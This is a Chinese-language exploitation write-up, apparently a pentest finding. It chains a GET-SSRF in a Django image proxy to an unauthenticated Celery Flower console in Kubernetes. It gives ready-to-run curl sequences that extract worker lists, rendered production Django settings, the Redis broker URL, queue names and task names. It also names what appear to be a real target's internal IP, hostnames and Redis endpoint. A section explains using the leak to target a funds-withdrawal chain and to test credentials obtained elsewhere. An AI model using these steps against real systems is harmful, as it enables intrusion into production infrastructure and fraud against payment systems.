# Celery Flower 管理台未授权（经 GET-SSRF 内网直达）→ 匿名读出 Celery 全拓扑 + 整份 Django 生产 settings + broker/队列/任务名

## 1. 漏洞本质

Flower 是 Celery 的 Web 监控台，默认监听 `:5555`，**认证是可选项**（`--basic_auth` / `--auth` / `--oauth2`）。
很多部署为了"内网可见就行"直接裸跑，再靠 ingress 隔离。一旦拿到一条能出站 GET 的原语
（本例：自研 Django 图片代理 `GET /cdn/images/<hash>/?url=<URL编码>`，匿名可用、回显上游 body），
`/`、`/workers`、`/worker/<hostname>`、`/broker`、`/tasks`、`/metrics`、`/healthcheck` 全部匿名可读。

三个高价值点：

1. `/worker/<hostname>`：Flower 为了展示 worker 的配置，会把该 worker 的 app 导入并渲染成 HTML，
   于是**响应体里带出整份 Django settings**（`config.settings.production`）：`DATABASES`（ENGINE/NAME/USER/PASSWORD/HOST/PORT）、
   `CLICKHOUSE_*`、`CELERY_BROKER_URL` / result backend、支付侧 `*_API_KEY`、`*_HMAC_SECRET`、
   `SECRET_KEY`、`OKTA_*` 等键名与结构。
   **注意：口令/密钥的值由模板统一掩码成 `********`**，本条只泄露端点、用户名、密钥"是否存在"与命名结构，
   不直接给明文口令。
2. `/broker`：**不用解析 settings**，页面正文直接给出 `Message broker <URL>`（口令位为 `**`）与**全部队列名**。
3. `/metrics`：约 160KB Prometheus 文本，`flower_task_runtime_seconds_count{task="<module>.<task>",worker="celery@<pod-name>"}`
   直接给出**生产任务全限定名**与真实 worker Pod 名，等于一份异步作业清单。

## 2. 前置条件

- Flower 在 K8s 内网（Pod IP:5555、`<svc>.svc.cluster.local:5555` 或私有 ingress 域名:5555），
  **未启用 basic auth / OAuth2 proxy / IP 白名单**；
- 有一条匿名、能回显上游 2xx body 的 GET SSRF（本例 `https://<SSRF_HOST>/cdn/images/<任意hash>/?url=<urlencoded>`；
  hash 只是缓存键，每次换随机值可避开 `md5(url)` 缓存）；
- 本机若有系统代理，必须 `curl --noproxy '*'`；
- `url` 参数必须编码（`curl -G --data-urlencode`），否则 `?json=1` 之类会被 `&` 截断。

## 3. 复现步骤

```bash
SSRF='https://<SSRF_HOST>/cdn/images'
F='http://<FLOWER_IP>:5555'          # 或 http://flower.<cluster>.<env>.<corp>.pro
                                     # 或 http://<svc>.<namespace>.svc.cluster.local:5555
new() { echo "$SSRF/$(openssl rand -hex 8)/"; }   # 每次新 hash，避开缓存

# 1) 阴性对照：不带 url 的同一路径
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' "$(new)"
# 期望 404 "Image not found"（几千字节）——证明后面的 200 来自内网，不是本地缓存

# 2) 探活：healthcheck
curl -sS --noproxy '*' -G --data-urlencode "url=$F/healthcheck" "$(new)"
# 期望 200 "OK"

# 3) 首页（未授权第一判据）
curl -sS --noproxy '*' -G --data-urlencode "url=$F/" "$(new)" -o idx.html
# 期望 200 且 <title>Workers · Flower</title>

# 4) worker 清单
curl -sS --noproxy '*' -G --data-urlencode "url=$F/workers?json=1" "$(new)" -o workers.json
python3 -c 'import json;d=json.load(open("workers.json"));print(len(d["data"]));[print(w["hostname"],w.get("processed")) for w in d["data"]]'

# 5) worker 详情 → 整份 Django settings（核心）
WH='celery%40<worker-hostname>'      # 就是从 workers.json 里抓到的 hostname，@ 要编码成 %40
curl -sS --noproxy '*' -G --data-urlencode "url=$F/worker/$WH" "$(new)" -o worker.html
wc -c worker.html
grep -oE "DATABASES|CELERY_BROKER_URL|CELERY_RESULT_BACKEND|CLICKHOUSE|SECRET_KEY|API_KEY|HMAC_SECRET|OKTA" worker.html | sort | uniq -c
grep -oE "'NAME': '[^']+'|'USER': '[^']+'|'HOST': '[^']+'|'PORT': '[^']+'" worker.html | sort -u

# 6) /broker：broker URL + 全部队列名（不用解析 settings）
curl -sS --noproxy '*' -G --data-urlencode "url=$F/broker" "$(new)" -o broker.html
grep -oE 'redis://[^"<[:space:]]*|amqp://[^"<[:space:]]*' broker.html | sort -u
# 页面表格里另列队列名：把 broker.html 里的 queue 链接文字抓出来

# 7) /tasks + /metrics：生产任务名与 worker Pod 名
curl -sS --noproxy '*' -G --data-urlencode "url=$F/tasks" "$(new)" -o tasks.html
curl -sS --noproxy '*' -G --data-urlencode "url=$F/metrics" "$(new)" -o metrics.txt
wc -c metrics.txt
grep -oE 'flower_task_runtime_seconds_count\{[^}]*\}' metrics.txt | head

# 8) 阴性对照：POST-only 端点用 GET 取不到（说明本轮只到读面）
curl -sS --noproxy '*' -G --data-urlencode "url=$F/tasks/datatable?draw=1&start=0&length=5" "$(new)" -o /dev/null -w '%{http_code}\n'
# 期望 404（上游非 2xx）；flower.js 中该端点 ajax type:'POST'；/api/tasks、/api/workers 亦 404
```

## 4. 判据表

| 现象 | 结论 |
|---|---|
| 不带 url → 404 "Image not found"（几 KB） | SSRF 对照成立，出站由 url 驱动 |
| `/healthcheck` → 200 `OK` | 上游是活着的 Flower |
| `/` → 200，`<title>Workers · Flower</title>` | Flower 无认证 |
| `/workers?json=1` → 200 JSON `{"data":[{"hostname":"celery@...","processed":N}]}` | worker 清单泄露 |
| `/worker/<hostname>` → 200 几十 KB HTML，正文含 `DATABASES {...}` / `CELERY_BROKER_URL` | 整份 Django settings 服务端渲染泄露（核心） |
| `/broker` → 200 HTML，正文含 `Message broker redis://...` 与队列名 | broker 与队列拓扑泄露 |
| `/metrics` → 200 Prometheus 文本，含 `flower_task_*{task="...",worker="celery@..."}` | 生产任务名 + worker Pod 名泄露 |
| `/tasks/datatable`、`/api/tasks`、`/api/workers` → 404 / 上游非 2xx | 正常：这些是 POST-only 或该构建无 REST blueprint，**不推翻**未授权结论 |
| 401 + `WWW-Authenticate: Basic` | 该实例开了 basic auth，**别记成未授权** |
| 200 但是登录页 HTML | 有前置 OAuth2 proxy，同样不是未授权 |

## 5. 泄露内容 → 怎么用（打到出金的定位价值）

- `workers.json` 的 hostname 直接暴露业务分域：`*coinflow*`（支付通道接入）、`*risk*`（风控评分/限额）、
  `*ledger*`/`*recon*`（账本与对账）。据此判断出款链路上有哪些异步环节、卡在哪一环。
- `/broker` 的队列名（本例 `clickhouse_watch` / `coinflow_watch` / `default` / `slack`）说明事件分发的业务线：
  `coinflow_watch` 对应出金通道回调/对账的消费队列，是判断"出款请求发出后由谁落地"的关键线索。
- `/metrics` 的任务全名（本例 `coinflow.resolve_withdrawer_id`、`clickhouse.watch_withdrawal_candidates`）
  直接点名出金链路的核心异步任务：`resolve_withdrawer_id` = 解析收款人/出款方 ID，
  `watch_withdrawal_candidates` = 扫描待处理提现。结合 `flower_task_*_count` / `runtime` 可判断这些任务是否在真实跑、
  吞吐多少，用于评估链路活性。
- worker 详情里的 `CELERY_BROKER_URL` / result backend：Redis/RabbitMQ 地址，
  是下一跳候选（若 broker 无口令可继续读队列；本轮 broker 口令位显示为 `**` 掩码，未拿到明文）。
- `DATABASES['default']`：生产 RDS 端点 + 库名 + 用户名（**口令掩码**）。
  RDS Proxy reader 端点与只读账号往往是"只读数据面"的入口，用别处泄露的凭据试连之前，
  先用它确认库名/账号拼写，避免盲猜。
- `CLICKHOUSE_*`：8123 HTTP 接口 + 库/用户名，通常是分析面，常有独立的弱鉴权。
- 密钥键名（`*_HMAC_SECRET`、`*_API_KEY`、`SECRET_KEY`、`OKTA_*`）：说明支付回调签名的算法族与
  IdP 位置；这些 key 名为后续"到别处找同值"（配置文件、镜像、CI 变量、DEBUG 页）提供检索词。

## 6. 边界（必须如实写进报告）

- settings 中的口令/密钥**值被模板掩码为 `********`**，`/broker` 的 URL 口令位为 `**`，本条**不产出明文凭据**；
- Flower 的控制类接口（`/api/task/revoke`、`/api/task/terminate`、`/api/worker/shutdown`）都是 **POST**，
  纯 GET SSRF 信道**无法验证**其可利用性——不要写成"可远程控制 worker"；
- 本条只读，不触发任何资金动作。

## 7. 失败常见原因

1. 走了系统代理 → 加 `--noproxy '*'`，否则拿到的是代理自己的 5xx/9B 页；
2. `url` 未编码 → 用 `curl -G --data-urlencode`，`%40` 手动编码 `@`；
3. hash 复用导致命中旧缓存 → 每次 `openssl rand -hex 8`；
4. Flower 域名/IP 不通 → 先用集群 Prometheus 的 `kube_ingress_path` / `kube_pod_info` 反查
   `*flower*` 的 pod IP 与端口（`kube_pod_info{namespace=~"*risk*"}`），再用 IP:5555 / svc:5555 直连；
5. 拿到 200 但是 HTML 登录页 → 该实例有 auth，换另一个 flower 实例或换集群；
6. `/worker/<host>` 404 → hostname 里的 `@` 没编码，或该 worker 已下线（重新拉 `/workers?json=1`）；
7. `/api/workers`、`/api/tasks` 404 且 body 是代理自身品牌页 → 说明上游非 2xx（该 Flower 未启用 REST blueprint），
   **不是** SSRF 失效，改用 `/workers`、`/tasks` 的 HTML 面取证。

## 8. 补充面（finding 603：同一实例的进一步枚举）

同一 Flower（`10.3.99.130:5555` = 命名空间 `mt-risk` 的 `risk-insights-flower`）除 `/workers`、`/worker/<host>` 外，
还有两个**匿名直读**页面，价值更直接（不用解析 settings 就能拿到 broker 与任务名），且**私有 ingress 主机名同样可达**：
`risk-insights-flower.mt-prod.ue2.<brand>.pro:5555` 与 `risk-insights-flower.mt-risk.svc.cluster.local:5555` 等价。

实测面（匿名、无 Cookie）：

```bash
SSRF='https://<SSRF_HOST>/cdn/images'
F='http://risk-insights-flower.mt-risk.svc.cluster.local:5555'
new() { echo "$SSRF/$(openssl rand -hex 8)/"; }

curl -sS --noproxy '*' -G --data-urlencode "url=$F/"        "$(new)" -o idx.html     # 200 "Workers · Flower" (12512B)
curl -sS --noproxy '*' -G --data-urlencode "url=$F/broker"  "$(new)" | grep -o 'redis[^"<]*'
# → Message broker redis://:**@redis-master.mt-data:6379/2
# 队列：clickhouse_watch / coinflow_watch / default / slack
curl -sS --noproxy '*' -G --data-urlencode "url=$F/tasks"   "$(new)" -o tasks.html
curl -sS --noproxy '*' -G --data-urlencode "url=$F/metrics" "$(new)" -o metrics.txt  # 162652B
grep -oE 'flower_task_runtime_seconds_count\{[^}]*\}' metrics.txt | head
# → flower_task_runtime_seconds_count{task="coinflow.resolve_withdrawer_id",worker="celery@risk-insights-worker-default-..."}
```

判据：`/` 200 且 `<title>Workers · Flower</title>`；`/broker` 200 且正文含 `redis://` 与队列名；
`/metrics` 200 `text/plain` 且含 `flower_task_*{task=...,worker=celery@...}`。
对照 `/api/workers` 经同一信道 404、body 是代理自身品牌 404 页（约 7KB）——REST blueprint 未启用，正常。
